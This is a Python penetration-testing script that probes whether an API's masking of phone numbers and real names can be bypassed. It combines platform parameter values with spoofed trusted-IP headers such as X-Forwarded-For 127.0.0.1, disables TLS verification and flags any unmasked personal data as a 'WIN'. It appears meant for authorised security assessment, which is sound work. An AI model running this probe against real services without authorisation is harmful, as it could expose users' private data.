#!/usr/bin/env python3
"""输入形态旁路矩阵：服务端到底 honour 哪些输入（platform 参数 × 信任 IP 头）。

典型用途：证明「服务端硬遮罩」不可旁路，一次 180 请求跑完就结案。

用法:
  python3 input_shape_matrix.py https://api.example.com /v1/user <TOKEN> --decode

判定: 任一格出现 ^1\\d{10}$ 手机号，或 realname 无 '*' 且长度>=2 ⇒ 命中。
全零 ⇒ 遮罩对返回值无条件套，与 IP/平台/UA 无关（写进报告作为「已证伪」）。
"""
import argparse
import base64
import json
import re
import sys

import urllib3
import requests

urllib3.disable_warnings()

PLATFORMS = ["h5", "app", "android", "ios", "web", "pc", "applet", "mini",
             "wx", "admin", "module", "saas", "native", ""]
HEADERS = {
    "no-hdr": {},
    "xff-lo": {"X-Forwarded-For": "127.0.0.1"},
    "xff-priv": {"X-Forwarded-For": "10.0.0.1"},
    "xff-chain": {"X-Forwarded-For": "127.0.0.1, 10.0.0.1, 172.16.0.1"},
    "xreal": {"X-Real-IP": "127.0.0.1"},
    "xclient": {"X-Client-IP": "127.0.0.1"},
    "trueclient": {"True-Client-IP": "127.0.0.1"},
    "forwarded": {"Forwarded": "for=127.0.0.1"},
    "cf": {"CF-Connecting-IP": "127.0.0.1"},
    "xorig": {"X-Originating-IP": "127.0.0.1"},
    "xremote": {"X-Remote-IP": "127.0.0.1", "X-Remote-Addr": "127.0.0.1"},
    "intranet": {"X-Forwarded-For": "192.168.1.1", "X-Real-IP": "192.168.1.1"},
    "localhost-hdr": {"Host": "localhost"},
    "ua-internal": {"User-Agent": "okhttp/4.9.0"},
}
PHONE_RE = re.compile(r"^1\d{10}$")
NAME_KEYS = ("realname", "real_name", "truename", "name")


def b64d(s):
    s = s.strip().replace("-", "+").replace("_", "/")
    s += "=" * (-len(s) % 4)
    return base64.b64decode(s).decode("utf-8", "replace")


def dec_env(data, skip=13):
    """base64(随机前缀 + base64(JSON)) 双层信封；失败原样返回。"""
    if not isinstance(data, str) or not data:
        return data
    try:
        return json.loads(b64d(b64d(data)[skip:])[skip:])
    except Exception:
        return data


def flatten(o, out, depth=0):
    if depth > 4:
        return
    if isinstance(o, dict):
        for k, v in o.items():
            if isinstance(v, (dict, list)):
                flatten(v, out, depth + 1)
            else:
                out.append((k, v))
    elif isinstance(o, list):
        for v in o[:20]:
            flatten(v, out, depth + 1)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base", help="https://api.example.com")
    ap.add_argument("path", help="/v1/user")
    ap.add_argument("token", help="Bearer token")
    ap.add_argument("--platform-param", default="platform")
    ap.add_argument("--decode", action="store_true", help="解 base64(前缀+b64(JSON)) 信封")
    ap.add_argument("--timeout", type=float, default=12.0)
    a = ap.parse_args()

    base_h = {"Accept": "application/json", "Authorization": "Bearer " + a.token}
    s = requests.Session()
    s.verify = False
    tested = wins = 0

    for pl in PLATFORMS:
        for hname, hdrs in HEADERS.items():
            h = dict(base_h)
            h.update(hdrs)
            params = {a.platform_param: pl} if pl else {}
            try:
                r = s.get(a.base + a.path, params=params, headers=h, timeout=a.timeout)
                j = r.json()
            except Exception:
                continue
            d = dec_env(j.get("data")) if a.decode else j.get("data")
            if not isinstance(d, (dict, list)):
                continue
            tested += 1
            kv = []
            flatten(d, kv)
            for k, v in kv:
                sv = str(v)
                if PHONE_RE.match(sv):
                    print("*** WIN platform=%r hdr=%s %s=%s" % (pl, hname, k, sv))
                    wins += 1
                elif k.lower() in NAME_KEYS and "*" not in sv and 2 <= len(sv) <= 8:
                    print("*** WIN platform=%r hdr=%s %s=%s" % (pl, hname, k, sv))
                    wins += 1

    print("tested=%d wins=%d" % (tested, wins))
    if wins == 0:
        print("VERDICT: mask is unconditional at the serializer -> falsified, stop testing headers")
    return 0


if __name__ == "__main__":
    sys.exit(main())
